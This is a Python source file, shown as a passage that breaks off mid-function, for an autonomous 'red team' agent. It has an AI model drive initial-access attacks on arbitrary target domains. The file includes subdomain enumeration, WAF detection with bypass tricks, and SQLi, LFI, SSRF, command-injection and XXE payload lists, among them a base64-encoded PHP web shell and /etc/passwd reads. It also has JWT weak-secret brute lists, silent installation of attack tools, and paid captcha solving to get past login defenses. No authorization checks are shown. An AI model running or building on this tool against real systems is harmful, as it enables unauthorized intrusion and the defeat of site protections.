#!/usr/bin/env python3
"""
Red Team Agent v3 — Elite autonomous initial access.
Contextual reasoning. Adaptive strategy. History compression. Real-time cost tracking.
Subdomain enumeration. Credential-aware login. Captcha solving.

Modes:
    Single URL       : python red_team_agent.py https://target.com
    Auto subdomains  : python red_team_agent.py target.com --enum-subs
    List of targets  : python red_team_agent.py --targets a.t.com,b.t.com,c.t.com
    With credentials : python red_team_agent.py https://target.com --creds admin:password
    Creds from file  : python red_team_agent.py https://target.com --creds-file creds.txt
    Background       : python red_team_agent.py https://target.com -b
    2captcha API     : python red_team_agent.py https://target.com --captcha-key YOUR_KEY
"""

import anthropic
import subprocess
import requests
import json
import sys
import os
import re
import time
import hashlib
import argparse
import signal
import base64
import io
from html.parser import HTMLParser
from concurrent.futures import ThreadPoolExecutor
from urllib.parse import urlparse, urljoin, urlencode
from datetime import datetime
import urllib3

# Optional: pytesseract for image captcha OCR
try:
    import pytesseract
    from PIL import Image
    HAS_TESSERACT = True
except ImportError:
    HAS_TESSERACT = False

# Optional: playwright for browser-based screenshot/captcha
try:
    from playwright.sync_api import sync_playwright
    HAS_PLAYWRIGHT = True
except ImportError:
    HAS_PLAYWRIGHT = False

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ─── Config ───────────────────────────────────────────────────────────────────
MODEL             = "claude-sonnet-4-6"
MAX_ITERATIONS    = 120
MAX_TOKENS        = 2048
BODY_LIMIT        = 3000
PARALLEL_WORKERS  = 30
CMD_LIMIT         = 4000
COMPRESS_AFTER    = 12    # compress history every N turns
KEEP_RECENT       = 8     # keep last N turns full
INPUT_COST_PER_M  = 3.0   # USD per million input tokens
OUTPUT_COST_PER_M = 15.0  # USD per million output tokens

# ─── Captcha / Auth / OSINT Config (runtime-overridden by CLI) ───────────────
CAPTCHA_API_KEY   = ""    # 2captcha.com API key (set via --captcha-key)
SHODAN_API_KEY    = os.environ.get("SHODAN_API_KEY", "")   # export SHODAN_API_KEY=...
LOGIN_TIMEOUT     = 30    # seconds to wait for login response
SUB_ENUM_TIMEOUT  = 120   # seconds for subfinder/amass
COMMON_SUBS       = [     # fallback DNS brute list when no tools available
    "www", "mail", "ftp", "admin", "api", "dev", "staging", "test",
    "portal", "vpn", "remote", "secure", "app", "web", "blog", "shop",
    "support", "help", "login", "auth", "sso", "cdn", "static", "assets",
    "media", "upload", "files", "docs", "wiki", "forum", "status",
    "monitor", "dashboard", "backend", "internal", "corp", "intranet",
]

# ─── Tech Fingerprint Signatures ──────────────────────────────────────────────
TECH_SIGS = {
    "WordPress":     {"headers": [], "cookies": ["wordpress_logged_in","wp-settings"], "body": ["wp-content","wp-includes","wp-json"], "paths": ["/wp-login.php"]},
    "Drupal":        {"headers": [], "cookies": ["SESS","SSESS"], "body": ["Drupal.settings","sites/all/modules","sites/default/files"], "paths": ["/sites/default/"]},
    "Joomla":        {"headers": [], "cookies": ["joomla_"], "body": ["/media/jui/","Joomla!","com_content"], "paths": ["/administrator/"]},
    "Laravel":       {"headers": [], "cookies": ["laravel_session"], "body": ["csrf-token","laravel"], "paths": []},
    "Django":        {"headers": [], "cookies": ["csrftoken","sessionid"], "body": ["csrfmiddlewaretoken","django"], "paths": ["/admin/login/"]},
    "Rails":         {"headers": ["X-Runtime"], "cookies": ["_session_id"], "body": ["authenticity_token","rails"], "paths": []},
    "Spring Boot":   {"headers": [], "cookies": ["JSESSIONID"], "body": ["Whitelabel Error Page","spring"], "paths": ["/actuator/","/actuator/env"]},
    "ASP.NET":       {"headers": ["X-Powered-By: ASP.NET","X-AspNet-Version","X-AspNetMvc-Version"], "cookies": ["ASP.NET_SessionId","ASPXAUTH",".ASPXFORMSAUTH"], "body": ["__VIEWSTATE","__EVENTVALIDATION","WebResource.axd"], "paths": []},
    "Express.js":    {"headers": ["X-Powered-By: Express"], "cookies": [], "body": [], "paths": []},
    "Next.js":       {"headers": ["X-Powered-By: Next.js"], "cookies": [], "body": ["__NEXT_DATA__","/_next/static"], "paths": []},
    "Flask":         {"headers": [], "cookies": ["session"], "body": ["Werkzeug","werkzeug"], "paths": []},
    "PHP":           {"headers": ["X-Powered-By: PHP"], "cookies": ["PHPSESSID"], "body": [], "paths": ["/phpinfo.php"]},
    "Java":          {"headers": [], "cookies": ["JSESSIONID"], "body": ["java.lang.","javax.servlet"], "paths": []},
    "nginx":         {"headers": ["Server: nginx"], "cookies": [], "body": ["<hr><center>nginx</center>"], "paths": []},
    "Apache":        {"headers": ["Server: Apache"], "cookies": [], "body": ["Apache/","Apache HTTP Server"], "paths": ["/server-status"]},
    "IIS":           {"headers": ["Server: Microsoft-IIS"], "cookies": [], "body": ["Microsoft-IIS","ASP.NET"], "paths": []},
    "Tomcat":        {"headers": ["Server: Apache-Coyote","Server: Apache Tomcat"], "cookies": ["JSESSIONID"], "body": ["Apache Tomcat","coyote"], "paths": ["/manager/html","/examples/"]},
    "Jenkins":       {"headers": ["X-Hudson","X-Jenkins"], "cookies": ["JSESSIONID"], "body": ["jenkins","Hudson CI"], "paths": ["/jenkins/","/job/"]},
    "Grafana":       {"headers": [], "cookies": ["grafana_session"], "body": ["Grafana","grafana"], "paths": ["/grafana/"]},
    "Elastic":       {"headers": [], "cookies": [], "body": ["elasticsearch","Elasticsearch"], "paths": ["/_cat/nodes","/_cluster/"]},
    "GraphQL":       {"headers": [], "cookies": [], "body": ["__typename","GraphQL","graphql"], "paths": ["/graphql","/api/graphql"]},
    "Swagger":       {"headers": [], "cookies": [], "body": ["swagger-ui","Swagger UI","openapi"], "paths": ["/swagger","/api-docs","/swagger-ui.html"]},
    "Strapi":        {"headers": [], "cookies": [], "body": ["strapi","Strapi"], "paths": ["/admin/"]},
    "Adminer":       {"headers": [], "cookies": ["adminer_"], "body": ["Adminer","adminer.php"], "paths": ["/adminer.php","/adminer/"]},
}

WAF_SIGS = {
    "Cloudflare":   {"headers": ["cf-ray","cf-cache-status","cf-request-id"], "body": ["Cloudflare Ray ID","cloudflare","__cf_bm"], "status": [403,503]},
    "AWS WAF":      {"headers": ["x-amzn-requestid","x-amz-cf-id","x-amzn-trace-id"], "body": ["AWS WAF","Request blocked"], "status": [403]},
    "Akamai":       {"headers": ["x-akamai-transformed","akamai-origin-hop","x-check-cacheable"], "body": ["Reference #","Access Denied","AkamaiGHost"], "status": [403]},
    "Imperva":      {"headers": ["x-iinfo","x-cdn=Imperva"], "body": ["incapsula","Incapsula","powered by Incapsula"], "status": [403]},
    "F5 BIG-IP":    {"headers": ["x-cnection","x-waf-status"], "body": ["The requested URL was rejected","F5 Networks"], "status": [403]},
    "Sucuri":       {"headers": ["x-sucuri-id","x-sucuri-cache"], "body": ["Sucuri WebSite Firewall","Access Denied - Sucuri"], "status": [403]},
    "ModSecurity":  {"headers": ["x-mod-sec"], "body": ["ModSecurity","NOYB","Not Acceptable!"], "status": [403,406]},
    "Wordfence":    {"headers": [], "body": ["generated by Wordfence","Wordfence"], "status": [403]},
    "Barracuda":    {"headers": ["x-barracuda-connect"], "body": ["Barracuda","barracuda"], "status": [403]},
    "Fortiweb":     {"headers": ["x-method-override"], "body": ["FortiGuard","FortiWeb"], "status": [403]},
}

WAF_BYPASSES = {
    "Cloudflare":  ["Use HTTP/1.0","Try PUT instead of POST","Add X-Originating-IP: 127.0.0.1","HEX-encode SQLi: 0x27","Unicode bypass: ' → %ef%bc%87","Add cloudflare-forwarded-proto: https","Try from Tor"],
    "AWS WAF":     ["Double URL-encode payloads","Use multipart boundary bypass","JSON nested bypass: {\"a\":{\"b\":\"payload\"}}","Break payloads across params","Use /* */ comments in SQLi"],
    "ModSecurity": ["Capitalize SQL keywords: sElEcT","Use /*!50000 SELECT*/","/*! comment bypass*/","URL-encode key chars","Use CHAR() function instead of strings"],
    "Imperva":     ["HPP: param=val1&param=val2","Fragmented cookies","Content-Type: application/json with form data"],
    "Generic":     ["Double URL-encode","Case variation: SeLeCt","HTML entities in input","Unicode equivalents","Comment insertion: SE/**/LECT","Null bytes: %00","Line terminator: %0d%0a"],
}

# ─── Fuzz Payload Database ────────────────────────────────────────────────────
FUZZ_PAYLOADS = {
    "sqli_detect": [
        "'", '"', "`", "\\", "';", '";',
        "' OR '1'='1", "' OR 1=1--", "\" OR \"1\"=\"1",
        "1' AND SLEEP(3)-- -", "1 AND SLEEP(3)", "1;WAITFOR DELAY '0:0:3'--",
        "' AND 1=CAST(version() AS int)--", "' AND extractvalue(1,concat(0x7e,version()))--",
        "') OR ('1'='1", "1' OR '1'='1'/*",
    ],
    "lfi_detect": [
        "../../../etc/passwd", "..%2f..%2f..%2fetc%2fpasswd",
        "....//....//....//etc/passwd", "%252e%252e%252fetc%252fpasswd",
        "..%c0%af..%c0%afetc%c0%afpasswd", "/%2e%2e/%2e%2e/etc/passwd",
        "php://filter/convert.base64-encode/resource=index",
        "php://filter/convert.base64-encode/resource=../config",
        "data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOyA/Pg==",
        "expect://id", "zip://shell.jpg%23payload.php",
        "/proc/self/environ", "/var/log/apache2/access.log",
        "C:\\windows\\win.ini", "..\\..\\..\\windows\\win.ini",
    ],
    "ssrf_detect": [
        "http://169.254.169.254/latest/meta-data/",
        "http://metadata.google.internal/computeMetadata/v1/",
        "http://169.254.169.254/metadata/instance",
        "http://127.0.0.1/", "http://0.0.0.0/",
        "http://[::1]/", "http://0x7f000001/", "http://127.1/",
        "file:///etc/passwd", "dict://127.0.0.1:6379/INFO",
        "gopher://127.0.0.1:6379/_*1%0d%0a",
    ],
    "ssti_detect": [
        "{{7*7}}", "${7*7}", "#{7*7}", "<%= 7*7 %>", "{7*7}",
        "${{7*7}}", "{{7*'7'}}", "{{config}}", "${self}",
        "{{'7'*7}}", "{% print 7*7 %}", "@(7*7)", "{{7|e}}",
    ],
    "cmdi_detect": [
        ";id", "|id", "`id`", "$(id)", "%0aid", "&&id", "||id", "\nid",
        ";sleep+5", "|sleep+5", "`sleep 5`", "$(sleep 5)",
        ";ping+-c+5+127.0.0.1", ";cat /etc/passwd",
        "1;ls", "1|whoami", "1`whoami`",
    ],
    "xxe_detect": [
        '<?xml version="1.0"?><!DOCTYPE x[<!ENTITY t SYSTEM "file:///etc/passwd">]><r>&t;</r>',
        '<?xml version="1.0"?><!DOCTYPE x[<!ENTITY t SYSTEM "http://169.254.169.254/">]><r>&t;</r>',
        '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ELEMENT foo ANY><!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
    ],
    "open_redirect": [
        "http://evil.com", "//evil.com", "\\evil.com",
        "/\\evil.com", "https://evil.com", "javascript:alert(1)",
        "//evil.com/%2f..", "http://evil.com#", "%2f%2fevil.com",
    ],
}

# Common JWT weak secrets for brute-force
JWT_WEAK_SECRETS = [
    "secret", "password", "admin", "key", "token", "123456", "qwerty",
    "jwt_secret", "jwt-secret", "your-256-bit-secret", "HS256", "changeme",
    "supersecret", "private", "secretkey", "my-secret", "default",
    "", "null", "undefined", "test", "dev", "development", "production",
]

# ─── Tool Registry ────────────────────────────────────────────────────────────
# Each entry: binary_name → install instructions (tried in order)
TOOL_REGISTRY = {
    "subfinder": [
        {"method": "go",  "pkg": "github.com/projectdiscovery/subfinder/v2/cmd/subfinder@latest"},
        {"method": "apt", "pkg": "subfinder"},
    ],
    "httpx": [
        {"method": "go",  "pkg": "github.com/projectdiscovery/httpx/cmd/httpx@latest"},
    ],
    "nuclei": [
        {"method": "go",  "pkg": "github.com/projectdiscovery/nuclei/v3/cmd/nuclei@latest"},
    ],
    "dnsx": [
        {"method": "go",  "pkg": "github.com/projectdiscovery/dnsx/cmd/dnsx@latest"},
    ],
    "ffuf": [
        {"method": "go",  "pkg": "github.com/ffuf/ffuf/v2@latest"},
        {"method": "apt", "pkg": "ffuf"},
    ],
    "nmap": [
        {"method": "apt",    "pkg": "nmap"},
        {"method": "yum",    "pkg": "nmap"},
        {"method": "winget", "pkg": "Insecure.Nmap"},
    ],
    "whatweb": [
        {"method": "apt", "pkg": "whatweb"},
        {"method": "gem", "pkg": "whatweb"},
    ],
    "wafw00f": [
        {"method": "pip", "pkg": "wafw00f"},
        {"method": "apt", "pkg": "wafw00f"},
    ],
    "sqlmap": [
        {"method": "pip", "pkg": "sqlmap"},
        {"method": "apt", "pkg": "sqlmap"},
    ],
    "wpscan": [
        {"method": "gem", "pkg": "wpscan"},
        {"method": "apt", "pkg": "wpscan"},
    ],
    "amass": [
        {"method": "apt", "pkg": "amass"},
        {"method": "go",  "pkg": "github.com/owasp-amass/amass/v4/...@master"},
    ],
    "gowitness": [
        {"method": "go", "pkg": "github.com/sensepost/gowitness@latest"},
    ],
    "masscan": [
        {"method": "apt", "pkg": "masscan"},
        {"method": "yum", "pkg": "masscan"},
    ],
}

# Wordlist search order (ffuf / gobuster)
WORDLIST_PATHS = [
    "/usr/share/seclists/Discovery/Web-Content/raft-medium-words.txt",
    "/usr/share/seclists/Discovery/Web-Content/common.txt",
    "/usr/share/wordlists/dirb/common.txt",
    "/usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt",
]

# Minimal built-in wordlist used when no file is found
BUILTIN_WORDLIST = [
    "admin","administrator","api","api/v1","api/v2","backup","backup.zip","backup.tar.gz",
    "config","config.php","config.json","console","cp","dashboard","db.sql","debug",
    ".env",".env.local",".env.production",".git/HEAD",".git/config",".htaccess",
    "actuator","actuator/env","actuator/heapdump","actuator/mappings",
    "adminer.php","phpmyadmin","pma","phpinfo.php","info.php","test.php",
    "wp-login.php","wp-admin","xmlrpc.php","wp-config.php.bak",
    "upload","uploads","files","media","attachments","import","export","tmp",
    "server-status","server-info","manager/html","jenkins","solr","kibana",
    "swagger","api-docs","openapi.json","graphql","rest","v1","v2",
    "login","signin","register","signup","forgot-password","reset-password",
    "auth","oauth","sso","saml","portal","panel","manage","backend","internal",
    "telescope","horizon","_profiler","health","status","ping","version",
    "sitemap.xml","robots.txt","web.config","appsettings.json",
    "dump.sql","database.sql","site.zip","app.zip",
]

# ─── Tool Installer ───────────────────────────────────────────────────────────
def _cmd_exists(name: str) -> bool:
    """Check if a binary is available on PATH."""
    import shutil
    return shutil.which(name) is not None

def _run_install(method: str, pkg: str) -> bool:
    """Attempt one install method. Returns True on success."""
    try:
        cmds = {
            "go":     f"go install {pkg}",
            "pip":    f"pip3 install --quiet --upgrade {pkg}",
            "apt":    f"DEBIAN_FRONTEND=noninteractive apt-get install -y -qq {pkg}",
            "yum":    f"yum install -y -q {pkg}",
            "gem":    f"gem install {pkg} --quiet",
            "winget": f"winget install --silent {pkg}",
        }
        cmd = cmds.get(method)
        if not cmd:
            return False
        r = subprocess.run(cmd, shell=True, capture_output=True, timeout=300)
        return r.returncode == 0
    except Exception:
        return False

def ensure_tools(wanted: list = None) -> dict:
    """
    Check which tools are installed. Auto-install missing ones if possible.
    Returns dict: tool → 'ok' | 'installed' | 'missing'.
    """
    wanted = wanted or list(TOOL_REGISTRY.keys())
    status = {}
    for tool in wanted:
        if _cmd_exists(tool):
            status[tool] = "ok"
            continue
        log(c(f"  [install] {tool} not found — trying to install...", "yellow"))
        installed = False
        for attempt in TOOL_REGISTRY.get(tool, []):
            if _run_install(attempt["method"], attempt["pkg"]):
                if _cmd_exists(tool):
                    installed = True
                    break
                # Go tools land in ~/go/bin — add to PATH
                go_bin = os.path.expanduser("~/go/bin")
                if os.path.isfile(os.path.join(go_bin, tool)):
                    os.environ["PATH"] = go_bin + os.pathsep + os.environ.get("PATH", "")
                    installed = _cmd_exists(tool)
                    if installed:
                        break
        status[tool] = "installed" if installed else "missing"
        log(c(f"  [install] {tool} → {status[tool]}", "green" if installed else "red"))
    return status

def get_wordlist() -> str:
    """Return the best available wordlist path, or write built-in to a temp file."""
    for p in WORDLIST_PATHS:
        if os.path.isfile(p):
            return p
    # Write built-in wordlist to temp file
    tmp = os.path.join(os.path.dirname(os.path.abspath(__file__)), "_builtin_wordlist.txt")
    if not os.path.isfile(tmp):
        with open(tmp, "w") as f:
            f.write("\n".join(BUILTIN_WORDLIST))
    return tmp

def update_nuclei_templates():
    """Update nuclei templates once per session (silent)."""
    try:
        subprocess.run(["nuclei", "-update-templates", "-silent"],
                       capture_output=True, timeout=120)
    except Exception:
        pass

# ─── HTTP Session ─────────────────────────────────────────────────────────────
SESSION = requests.Session()
SESSION.verify = False
SESSION.headers["User-Agent"] = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
    "AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36"
)

# ─── Global State ─────────────────────────────────────────────────────────────
findings          = []
start_time        = datetime.now()
_session_in_tok   = 0   # cumulative across all targets
_session_out_tok  = 0
_resp_cache: dict = {}  # url_base → md5 for dedup

# Agent's persistent mental model — injected compactly, NOT stored in message history
_state = {
    "app_purpose":    "",
    "tech_stack":     [],
    "endpoints":      [],
    "users":          [],
    "params":         [],
    "attack_surface": [],
    "strategy":       "initial_recon",
    "notes":          [],
}

# ─── Logging ──────────────────────────────────────────────────────────────────
USE_COLOR = sys.stdout.isatty()

def log(*args, **kw):
    print(*args, **kw, flush=True)

def c(text, col):
    if not USE_COLOR:
        return str(text)
    codes = {
        "red": "\033[91m", "yellow": "\033[93m", "cyan": "\033[96m",
        "green": "\033[92m", "white": "\033[97m", "blue": "\033[94m",
        "dim": "\033[2m", "reset": "\033[0m",
    }
    return f"{codes.get(col,'')}{text}{codes['reset']}"

SEV_COLOR = {"CRITICAL": "red", "HIGH": "yellow", "MEDIUM": "blue", "LOW": "green", "INFO": "cyan"}

def cost_str(in_tok: int, out_tok: int) -> str:
    usd = (in_tok * INPUT_COST_PER_M + out_tok * OUTPUT_COST_PER_M) / 1_000_000
    return f"${usd:.4f} ({in_tok // 1000}k in / {out_tok // 1000}k out)"

# ─── Subdomain Enumeration ────────────────────────────────────────────────────
def _tool_available(name: str) -> bool:
    try:
        subprocess.run([name, "--version"], capture_output=True, timeout=5)
        return True
    except Exception:
        return False

def _enum_via_crtsh(domain: str) -> list:
    """Query crt.sh certificate transparency logs — no external tools needed."""
    try:
        resp = requests.get(
            f"https://crt.sh/?q=%.{domain}&output=json",
            timeout=30, verify=False
        )
        if resp.status_code != 200:
            return []
        subs = set()
        for cert in resp.json():
            for name in cert.get("name_value", "").split("\n"):
                name = name.strip().lstrip("*.")
                if name.endswith(f".{domain}") or name == domain:
                    subs.add(name)
        return sorted(subs)
    except Exception as e:
        log(f"  [crt.sh] error: {e}")
        return []

def _enum_via_dns_brute(domain: str) -> list:
    """DNS brute-force with common subdomain wordlist."""
    import socket
    found = []
    def check(sub):
        fqdn = f"{sub}.{domain}"
        try:
            socket.getaddrinfo(fqdn, None, timeout=3)
            return fqdn
        except Exception:
            return None
    with ThreadPoolExecutor(max_workers=50) as ex:
        results = list(ex.map(check, COMMON_SUBS))
    return [r for r in results if r]

def enumerate_subdomains(domain: str) -> list:
    """
    Enumerate subdomains using best available method:
    subfinder → amass → crt.sh API → DNS brute.
    Returns list of FQDNs (without scheme).
    """
    domain = domain.lower().strip()
    # Strip scheme if user passed a full URL
    if "://" in domain:
        domain = urlparse(domain).netloc or domain
    domain = domain.split(":")[0]  # strip port

    log(c(f"\n[*] Enumerating subdomains for: {domain}", "cyan"))

    subdomains = set()

    if _tool_available("subfinder"):
        log("  [subfinder] running...")
        try:
            r = subprocess.run(
                ["subfinder", "-d", domain, "-silent", "-timeout", "30"],
                capture_output=True, text=True, timeout=SUB_ENUM_TIMEOUT
            )
            for line in r.stdout.splitlines():
                line = line.strip()
                if line:
                    subdomains.add(line)
            log(f"  [subfinder] found {len(subdomains)}")
        except Exception as e:
            log(f"  [subfinder] error: {e}")

    if _tool_available("amass") and len(subdomains) < 5:
        log("  [amass] running (passive)...")
        try:
            r = subprocess.run(
                ["amass", "enum", "-passive", "-d", domain, "-timeout", "2"],
                capture_output=True, text=True, timeout=SUB_ENUM_TIMEOUT
            )
            for line in r.stdout.splitlines():
                line = line.strip()
                if line and "." in line:
                    subdomains.add(line)
            log(f"  [amass] total now {len(subdomains)}")
        except Exception as e:
            log(f"  [amass] error: {e}")

    # Always augment with crt.sh (free, no tools)
    log("  [crt.sh] querying certificate transparency...")
    crt_subs = _enum_via_crtsh(domain)
    subdomains.update(crt_subs)
    log(f"  [crt.sh] found {len(crt_subs)} (total {len(subdomains)})")

    # DNS brute as last resort or to fill gaps
    if len(subdomains) < 3:
        log("  [dns-brute] running fallback...")
        dns_subs = _enum_via_dns_brute(domain)
        subdomains.update(dns_subs)
        log(f"  [dns-brute] found {len(dns_subs)}")

    result = sorted(subdomains)
    log(c(f"  [*] Total unique subdomains: {len(result)}", "cyan"))
    for s in result:
        log(f"      {s}")
    return result

# ─── HTML Parser ──────────────────────────────────────────────────────────────
class PageParser(HTMLParser):
    def __init__(self):
        super().__init__()
        self.title = ""; self.forms = []; self.links = []
        self.comments = []; self.meta = []
        self._form = None; self._in_title = False; self._texts = []

    def handle_starttag(self, tag, attrs):
        a = dict(attrs)
        if tag == "title":
            self._in_title = True
        elif tag == "form":
            self._form = {"action": a.get("action", ""), "method": a.get("method", "GET").upper(), "fields": []}
            self.forms.append(self._form)
        elif tag in ("input", "select", "textarea") and self._form:
            self._form["fields"].append({
                "name": a.get("name", ""), "type": a.get("type", "text"), "value": a.get("value", "")
            })
        elif tag == "a":
            href = a.get("href", "")
            if href and not href.startswith(("#", "javascript", "mailto", "tel")):
                self.links.append(href)
        elif tag == "meta":
            n = a.get("name", "").lower()
            if n in ("generator", "framework", "author", "description"):
                self.meta.append(f"{n}={a.get('content', '')}")

    def handle_endtag(self, tag):
        if tag == "title": self._in_title = False
        if tag == "form":  self._form = None

    def handle_data(self, data):
        d = data.strip()
        if self._in_title and d:
            self.title = d
        elif d and len(d) > 5:
            self._texts.append(d)

    def handle_comment(self, data):
        d = data.strip()
        if d and len(d) > 3:
            self.comments.append(d[:200])

def parse_html(html: str) -> dict:
    p = PageParser()
    try:
        p.feed(html[:60000])
    except Exception:
        pass
    text = re.sub(r'\s+', ' ', " ".join(p._texts)).strip()
    return {
        "title": p.title, "forms": p.forms[:8],
        "links": list(dict.fromkeys(p.links))[:25],
        "comments": p.comments[:5], "meta": p.meta[:5],
        "text": text[:1200],
    }

KEEP_HDRS = {
    'server', 'x-powered-by', 'x-generator', 'x-aspnet-version', 'x-aspnetmvc-version',
    'x-runtime', 'content-type', 'location', 'set-cookie', 'www-authenticate',
    'access-control-allow-origin', 'access-control-allow-credentials', 'x-frame-options',
    'x-backend', 'x-version', 'x-debug', 'via', 'x-cache', 'x-content-type-options',
}

def slim_headers(h: dict) -> dict:
    return {k: v for k, v in h.items() if k.lower() in KEEP_HDRS}

def is_cached_response(url: str, content: bytes) -> bool:
    key = url.split('?')[0]
    h = hashlib.md5(content).hexdigest()[:8]
    if _resp_cache.get(key) == h:
        return True
    _resp_cache[key] = h
    return False

def build_payload(resp, t0: float) -> dict:
    elapsed_ms = int((time.time() - t0) * 1000)
    cached = is_cached_response(str(resp.url), resp.content)
    ct = resp.headers.get("Content-Type", "").lower()
    out = {
        "status": resp.status_code,
        "url":    str(resp.url),
        "headers": slim_headers(dict(resp.headers)),
        "length": len(resp.content),
    }
    if elapsed_ms > 800:
        out["response_time_ms"] = elapsed_ms
    if cached:
        out["cached"] = True
        return out
    if resp.history:
        out["redirects"] = [str(r.url) for r in resp.history]
    if "html" in ct:
        p = parse_html(resp.text)
        out.update({
            "title": p["title"], "forms": p["forms"], "links": p["links"],
            "comments": p["comments"], "meta": p["meta"], "text": p["text"],
        })
    else:
        body = resp.text[:BODY_LIMIT]
        if len(resp.text) > BODY_LIMIT:
            body += f"\n...[+{len(resp.text) - BODY_LIMIT} chars]"
        out["body"] = body
    return out

# ─── Fingerprinting Engine ────────────────────────────────────────────────────
def tool_fingerprint(url: str) -> dict:
    """
    Deep tech-stack fingerprinting. Checks headers, cookies, body patterns,
    error pages, and known paths. Returns detected technologies + confidence.
    """
    detected = {}
    raw_headers = {}
    raw_cookies = {}
    html_body = ""

    try:
        r = SESSION.get(url, timeout=15, allow_redirects=True)
        raw_headers = {k.lower(): v for k, v in r.headers.items()}
        raw_cookies = {k.lower(): v for k, v in SESSION.cookies.get_dict().items()}
        html_body = r.text[:50000]
    except Exception as e:
        return {"error": str(e)}

    # Also probe a non-existent path to get error page signatures
    error_body = ""
    try:
        er = SESSION.get(url.rstrip("/") + "/this_page_will_never_exist_xyz123", timeout=8)
        error_body = er.text[:10000]
    except Exception:
        pass

    combined = (html_body + error_body).lower()

    for tech, sigs in TECH_SIGS.items():
        score = 0
        evidence = []

        for hdr in sigs.get("headers", []):
            k, _, v = hdr.partition(": ")
            k = k.lower()
            if k in raw_headers and (not v or v.lower() in raw_headers[k].lower()):
                score += 3
                evidence.append(f"header:{hdr}")

        for ck in sigs.get("cookies", []):
            if any(ck.lower() in c for c in raw_cookies):
                score += 3
                evidence.append(f"cookie:{ck}")

        for pattern in sigs.get("body", []):
            if pattern.lower() in combined:
                score += 2
                evidence.append(f"body:{pattern}")

        if score > 0:
            detected[tech] = {"confidence": min(score * 10, 99), "evidence": evidence}

    # Extract version numbers from headers
    versions = {}
    for h in ("server", "x-powered-by", "x-aspnet-version", "x-runtime", "x-generator"):
        if h in raw_headers:
            versions[h] = raw_headers[h]

    # Check for interesting meta tags
    meta_gen = re.findall(r'<meta[^>]+name=["\']generator["\'][^>]+content=["\']([^"\']+)["\']', html_body, re.I)

    # Detect DB type from error messages
    db_hints = {}
    db_patterns = {
        "MySQL":      r"(you have an error in your sql syntax|mysql_fetch|mysql_num_rows)",
        "PostgreSQL": r"(pg_query|pg_exec|postgresql|unterminated quoted string)",
        "MSSQL":      r"(microsoft sql|odbc sql server|unclosed quotation mark|incorrect syntax near)",
        "Oracle":     r"(ora-\d{5}|oracle.*driver|quoted string not properly terminated)",
        "SQLite":     r"(sqlite_error|sqlite3\.operationalerror|no such table)",
        "MongoDB":    r"(mongoerror|bson|uncaught exception.*mongodb)",
    }
    for db, pat in db_patterns.items():
        if re.search(pat, combined, re.I):
            db_hints[db] = "error pattern"

    return {
        "url":       url,
        "detected":  detected,
        "versions":  versions,
        "meta":      meta_gen[:5],
        "db_hints":  db_hints,
        "summary":   list(detected.keys()),
    }


def tool_waf_detect(url: str) -> dict:
    """
    Detect WAF vendor by sending trigger payloads and analyzing the response.
    Returns detected WAF(s) and specific bypass techniques to use.
    """
    trigger = "' OR 1=1-- <script>alert(1)</script> ../etc/passwd"
    detected_wafs = []

    def check_response(resp_text: str, resp_headers: dict, status: int) -> list:
        found = []
        rl = resp_text.lower()
        hl = {k.lower(): v.lower() for k, v in resp_headers.items()}
        for waf, sigs in WAF_SIGS.items():
            score = 0
            if any(h.lower() in hl for h in sigs.get("headers", [])):
                score += 3
            if any(b.lower() in rl for b in sigs.get("body", [])):
                score += 2
            if status in sigs.get("status", []):
                score += 1
            if score >= 2:
                found.append(waf)
        return found

    # Normal request baseline
    try:
        base = SESSION.get(url, timeout=10)
        base_len = len(base.content)
        base_status = base.status_code
    except Exception:
        base_len = base_status = 0

    # Trigger request
    try:
        r = SESSION.get(url, params={"q": trigger, "s": trigger}, timeout=10)
        detected_wafs = check_response(r.text, dict(r.headers), r.status_code)
        if not detected_wafs and (r.status_code in (403, 406, 429, 503) or
                                   abs(len(r.content) - base_len) > 500):
            detected_wafs = ["Unknown WAF"]
    except Exception as e:
        return {"error": str(e), "waf": None}

    # POST trigger
    if not detected_wafs:
        try:
            rp = SESSION.post(url, data={"input": trigger}, timeout=10)
            detected_wafs = check_response(rp.text, dict(rp.headers), rp.status_code)
        except Exception:
            pass

    bypasses = []
    for waf in detected_wafs:
        bypasses.extend(WAF_BYPASSES.get(waf, WAF_BYPASSES["Generic"]))

    return {
        "waf_detected": detected_wafs,
        "bypass_techniques": list(dict.fromkeys(bypasses))[:12],
        "protected": len(detected_wafs) > 0,
    }

# ─── Captcha Solver ───────────────────────────────────────────────────────────
_CAPTCHA_PATTERNS = {
    "recaptcha":  re.compile(r"(g-recaptcha|www\.google\.com/recaptcha|grecaptcha)", re.I),
    "hcaptcha":   re.compile(r"(h-captcha|hcaptcha\.com)", re.I),
    "image":      re.compile(r'<img[^>]+(?:captcha|verify|code)[^>]*>', re.I),
    "text_input": re.compile(r'(?:captcha|verification.?code|enter.?code)', re.I),
}

def detect_captcha(html: str) -> str:
    """Returns captcha type: 'recaptcha', 'hcaptcha', 'image', 'text', or ''."""
    for kind, pat in _CAPTCHA_PATTERNS.items():
        if pat.search(html):
            return kind
    return ""

def _extract_sitekey(html: str) -> str:
    m = re.search(r'data-sitekey=["\']([^"\']+)["\']', html)
    return m.group(1) if m else ""

def _solve_via_2captcha(site_key: str, page_url: str, captcha_type: str = "recaptcha") -> str:
    """Submit to 2captcha and poll for result. Returns solution token or ''."""
    if not CAPTCHA_API_KEY:
        log(c("  [captcha] 2captcha key not set (--captcha-key). Cannot solve reCAPTCHA/hCaptcha.", "yellow"))
        return ""
    try:
        method = "userrecaptcha" if captcha_type == "recaptcha" else "hcaptcha"
        in_resp = requests.post("http://2captcha.com/in.php", data={
            "key":        CAPTCHA_API_KEY,
            "method":     method,
            "googlekey":  site_key,
            "pageurl":    page_url,
            "json":       1,
        }, timeout=30)
        data = in_resp.json()
        if data.get("status") != 1:
            log(c(f"  [2captcha] submit error: {data}", "yellow"))
            return ""
        captcha_id = data["request"]
        log(f"  [2captcha] submitted id={captcha_id}, polling...")
        for _ in range(24):  # poll up to 2 minutes
            time.sleep(5)
            poll = requests.get("http://2captcha.com/res.php", params={
                "key": CAPTCHA_API_KEY, "action": "get",
                "id": captcha_id, "json": 1,
            }, timeout=10).json()
            if poll.get("status") == 1:
